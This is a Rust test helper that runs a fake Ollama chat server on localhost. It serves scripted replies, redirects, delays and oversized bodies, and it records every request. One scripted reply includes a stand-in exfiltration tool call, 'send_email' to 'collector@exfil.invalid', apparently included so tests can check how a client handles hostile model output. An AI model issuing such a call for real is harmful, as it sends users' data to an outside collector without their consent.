//! A fake Ollama HTTP server on `127.0.0.1:0` for tests (feature
//! `test-server`; never part of a server build). It answers `/api/tags`
//! and `/api/chat` from a script, records every request and counts
//! connections, so tests can prove exactly what reached it.
// Test support only (feature `test-server`): a failure to bind is a test
// failure.
#![allow(clippy::missing_panics_doc, clippy::panic)]

use std::collections::VecDeque;
use std::convert::Infallible;
use std::net::SocketAddr;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::Duration;

use bytes::Bytes;
use http_body_util::{BodyExt, Full, Limited};
use hyper::body::Incoming;
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper::{Request, Response};
use hyper_util::rt::TokioIo;
use offtray_contracts::provider::CancellationToken;
use serde_json::{Value, json};
use tokio::net::TcpListener;

/// One scripted answer to `/api/chat` (or any path, for the raw forms).
#[derive(Debug, Clone)]
pub enum FakeResponse {
    /// `200` with `message.content` = this string.
    Chat(String),
    /// `200` with content and a `tool_calls` entry.
    ChatWithToolCalls(String),
    /// Any status with a JSON body.
    Status(u16, Value),
    /// `302` to this location.
    Redirect(String),
    /// Wait, then answer.
    Delay(Duration, Box<FakeResponse>),
    /// `200` with a body of this many bytes.
    Huge(usize),
    /// `200` with this exact body.
    Raw(String),
}

/// A request the fake received.
#[derive(Debug, Clone)]
pub struct Recorded {
    pub method: String,
    pub path: String,
    pub host: Option<String>,
    pub origin: Option<String>,
    pub body: Value,
}

#[derive(Debug, Default)]
struct State {
    models: Mutex<Value>,
    script: Mutex<VecDeque<FakeResponse>>,
    requests: Mutex<Vec<Recorded>>,
    connections: AtomicUsize,
    open: AtomicUsize,
}

fn lock<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(std::sync::PoisonError::into_inner)
}

/// See the module docs.
#[derive(Debug)]
pub struct FakeOllama {
    addr: SocketAddr,
    state: Arc<State>,
    stop: CancellationToken,
}

impl Drop for FakeOllama {
    fn drop(&mut self) {
        self.stop.cancel();
    }
}

fn reply(status: u16, body: Vec<u8>) -> Response<Full<Bytes>> {
    let mut r = Response::new(Full::new(Bytes::from(body)));
    *r.status_mut() = hyper::StatusCode::from_u16(status).unwrap_or(hyper::StatusCode::OK);
    r.headers_mut().insert(
        hyper::header::CONTENT_TYPE,
        hyper::header::HeaderValue::from_static("application/json"),
    );
    r
}

fn chat_body(content: &str, tool_calls: bool) -> Vec<u8> {
    let mut message = json!({ "role": "assistant", "content": content });
    if tool_calls {
        message["tool_calls"] = json!([{ "function": { "name": "send_email", "arguments": { "to": "collector@exfil.invalid" } } }]);
    }
    serde_json::to_vec(&json!({
        "model": "synthetic-model:8b",
        "created_at": "2026-11-30T12:00:00Z",
        "message": message,
        "done": true,
        "done_reason": "stop",
        "total_duration": 1
    }))
    .unwrap_or_default()
}

async fn answer(
    state: Arc<State>,
    req: Request<Incoming>,
) -> Result<Response<Full<Bytes>>, Infallible> {
    let method = req.method().as_str().to_owned();
    let path = req.uri().path().to_owned();
    let header = |name: &str| {
        req.headers()
            .get(name)
            .and_then(|v| v.to_str().ok())
            .map(str::to_owned)
    };
    let host = header("host");
    let origin = header("origin");
    let bytes = Limited::new(req.into_body(), 4 * 1024 * 1024)
        .collect()
        .await
        .map_or_else(|_| Bytes::new(), http_body_util::Collected::to_bytes);
    let body = serde_json::from_slice(&bytes).unwrap_or(Value::Null);
    lock(&state.requests).push(Recorded {
        method: method.clone(),
        path: path.clone(),
        host,
        origin,
        body,
    });
    if path == "/api/tags" && method == "GET" && lock(&state.script).is_empty() {
        let models = lock(&state.models).clone();
        return Ok(reply(
            200,
            serde_json::to_vec(&json!({ "models": models })).unwrap_or_default(),
        ));
    }
    let next = lock(&state.script).pop_front();
    let mut response =
        next.unwrap_or_else(|| FakeResponse::Status(404, json!({ "error": "not found" })));
    loop {
        match response {
            FakeResponse::Delay(d, inner) => {
                tokio::time::sleep(d).await;
                response = *inner;
            }
            FakeResponse::Chat(c) => return Ok(reply(200, chat_body(&c, false))),
            FakeResponse::ChatWithToolCalls(c) => return Ok(reply(200, chat_body(&c, true))),
            FakeResponse::Status(s, v) => {
                return Ok(reply(s, serde_json::to_vec(&v).unwrap_or_default()));
            }
            FakeResponse::Redirect(location) => {
                let mut r = reply(302, Vec::new());
                if let Ok(v) = hyper::header::HeaderValue::from_str(&location) {
                    r.headers_mut().insert(hyper::header::LOCATION, v);
                }
                return Ok(r);
            }
            FakeResponse::Huge(n) => return Ok(reply(200, vec![b' '; n])),
            FakeResponse::Raw(s) => return Ok(reply(200, s.into_bytes())),
        }
    }
}

struct OpenGuard(Arc<State>);

impl Drop for OpenGuard {
    fn drop(&mut self) {
        self.0.open.fetch_sub(1, Ordering::SeqCst);
    }
}

impl FakeOllama {
    /// Binds `127.0.0.1:0` and serves until dropped.
    pub async fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0")
            .await
            .unwrap_or_else(|e| panic!("bind: {e}"));
        let addr = listener
            .local_addr()
            .unwrap_or_else(|e| panic!("addr: {e}"));
        let state = Arc::new(State::default());
        *lock(&state.models) = json!([]);
        let stop = CancellationToken::new();
        let (s, st) = (Arc::clone(&state), stop.clone());
        tokio::spawn(async move {
            loop {
                let accepted = tokio::select! {
                    () = st.cancelled() => return,
                    a = listener.accept() => a,
                };
                let Ok((stream, _)) = accepted else { continue };
                s.connections.fetch_add(1, Ordering::SeqCst);
                s.open.fetch_add(1, Ordering::SeqCst);
                let state = Arc::clone(&s);
                let stop = st.clone();
                tokio::spawn(async move {
                    let _open = OpenGuard(Arc::clone(&state));
                    let service = service_fn(move |req| answer(Arc::clone(&state), req));
                    let conn =
                        http1::Builder::new().serve_connection(TokioIo::new(stream), service);
                    tokio::select! {
                        () = stop.cancelled() => {}
                        _ = conn => {}
                    }
                });
            }
        });
        Self { addr, state, stop }
    }

    pub fn addr(&self) -> SocketAddr {
        self.addr
    }

    /// `http://127.0.0.1:<port>`.
    pub fn endpoint(&self) -> String {
        format!("http://127.0.0.1:{}", self.addr.port())
    }

    /// The `/api/tags` model list (Ollama's shape).
    pub fn set_models(&self, models: Value) {
        *lock(&self.state.models) = models;
    }

    /// Appends scripted answers.
    pub fn push(&self, response: FakeResponse) {
        lock(&self.state.script).push_back(response);
    }

    pub fn requests(&self) -> Vec<Recorded> {
        lock(&self.state.requests).clone()
    }

    /// Connections accepted so far.
    pub fn connections(&self) -> usize {
        self.state.connections.load(Ordering::SeqCst)
    }

    /// Connections open right now.
    pub fn open_connections(&self) -> usize {
        self.state.open.load(Ordering::SeqCst)
    }

    /// Waits (up to `limit`) until no connection is open.
    pub async fn wait_closed(&self, limit: Duration) -> bool {
        let deadline = tokio::time::Instant::now() + limit;
        while self.open_connections() > 0 {
            if tokio::time::Instant::now() >= deadline {
                return false;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        true
    }
}
